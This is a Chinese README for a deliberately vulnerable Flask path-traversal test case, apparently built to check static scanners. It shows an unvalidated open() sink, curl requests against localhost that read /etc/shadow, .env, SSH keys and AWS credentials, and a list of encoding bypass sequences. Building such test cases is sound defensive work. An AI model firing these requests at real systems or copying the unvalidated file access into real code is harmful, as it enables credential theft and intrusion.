# Path Traversal Test Case 01 - Basic (No Defense)

## 漏洞描述
本测试用例展示了基础的目录穿越漏洞，用户可以通过`../`序列访问应用程序目录之外的文件和目录。

## 架构
- **入口点**: `app.py` - Flask文件读取API
- **控制器**: `routes/file.py` - 文件读取控制器
- **服务层**: `services/file.py` - 文件系统操作 **(SINK点)**
- **模型层**: `models/file_access_log.py` - 访问日志

## 数据流
```
HTTP Request (filename parameter)
    ↓
app.py:read_file() [SOURCE]
    ↓
FileController.get_file_content() [PROPAGATION]
    ↓
FileService.read_file() [SINK - PATH TRAVERSAL]
    ↓
open(user_controlled_path) [FILE ACCESS]
```

## 漏洞点

### 文件读取漏洞 (`services/file.py:11-29`)

**漏洞说明**:
- 用户输入的`filename`参数直接传递给`open()`函数
- 没有任何路径验证或规范化
- 攻击者可以使用`../`序列访问任意文件

**漏洞代码**:
```python
def read_file(self, filepath):
    """
    SINK: Path traversal in file reading
    Directly opens user-provided filepath
    """
    try:
        # VULNERABILITY: No path validation
        # User can provide ../../../etc/passwd
        with open(filepath, 'r', encoding='utf-8') as f:
            content = f.read()
        return content
    except FileNotFoundError:
        return None
```

**数据流路径**:
1. `app.py:read_file()` - 从URL查询参数获取filename [SOURCE]
2. `FileController.get_file_content()` - 仅检查filename长度 [WEAK VALIDATION]
3. `FileService.read_file()` - 直接使用用户输入打开文件 [SINK]

**攻击示例**:
```bash
# 读取系统文件 (Linux)
curl "http://localhost:5006/api/files/read?filename=../../../etc/passwd"

# 读取系统文件 (Windows)
curl "http://localhost:5006/api/files/read?filename=..\..\..\..\Windows\System32\drivers\etc\hosts"

# 读取应用配置文件
curl "http://localhost:5006/api/files/read?filename=../../../../config/database.yml"

# 读取环境变量文件
curl "http://localhost:5006/api/files/read?filename=../../../../.env"

# 读取SSH私钥
curl "http://localhost:5006/api/files/read?filename=../../../../../home/user/.ssh/id_rsa"
```

## 路径穿越技术

### 基础穿越序列:
```
../
..\
..\/
..\/
```

### URL编码:
```
%2e%2e%2f      (../)
%2e%2e/        (../)
..%2f          (../)
%2e%2e%5c      (..\)
```

### 双重编码:
```
%252e%252e%252f  (%2e%2e%2f -> ../)
```

### Unicode编码:
```
..%c0%af       (../)
..%c1%9c       (..\)
```

### 绝对路径:
```
/etc/passwd
C:\Windows\System32\config\sam
```

## 攻击场景

### 场景1: 配置文件泄露
```bash
# 读取数据库配置
curl "http://localhost:5006/api/files/read?filename=../../../config/database.ini"

# 读取API密钥
curl "http://localhost:5006/api/files/read?filename=../../../.env"

# 读取应用配置
curl "http://localhost:5006/api/files/read?filename=../../../../config/settings.yaml"
```

### 场景2: 源码泄露
```bash
# 读取应用源码
curl "http://localhost:5006/api/files/read?filename=../../../app.py"

# 读取控制器代码
curl "http://localhost:5006/api/files/read?filename=../../../routes/file.py"

# 读取服务层代码
curl "http://localhost:5006/api/files/read?filename=../../../services/file.py"
```

### 场景3: 系统信息收集
```bash
# Linux系统信息
curl "http://localhost:5006/api/files/read?filename=../../../etc/passwd"
curl "http://localhost:5006/api/files/read?filename=../../../etc/shadow"
curl "http://localhost:5006/api/files/read?filename=../../../proc/version"

# Windows系统信息
curl "http://localhost:5006/api/files/read?filename=..\..\..\..\Windows\win.ini"
curl "http://localhost:5006/api/files/read?filename=..\..\..\..\Windows\System32\drivers\etc\hosts"
```

### 场景4: 凭证窃取
```bash
# 读取SSH密钥
curl "http://localhost:5006/api/files/read?filename=../../../../../home/user/.ssh/id_rsa"

# 读取AWS凭证
curl "http://localhost:5006/api/files/read?filename=../../../../../home/user/.aws/credentials"

# 读取Git配置
curl "http://localhost:5006/api/files/read?filename=../../../../../home/user/.gitconfig"
```

## 影响范围
1. **机密性**: 读取任意敏感文件（配置、密钥、源码、系统文件）
2. **权限提升**: 读取SSH密钥、凭证文件用于进一步攻击
3. **信息泄露**: 暴露系统架构、用户信息、应用逻辑

## 预期检测
静态扫描工具应该检测到:
- 用户输入直接用于文件路径
- 缺少路径规范化和验证
- 没有限制访问到特定基础目录
- `os.path.join()`不能防止路径穿越
- `open()`, `os.listdir()`, `os.remove()`使用用户输入
- 缺少路径白名单
- 没有使用安全的路径处理函数
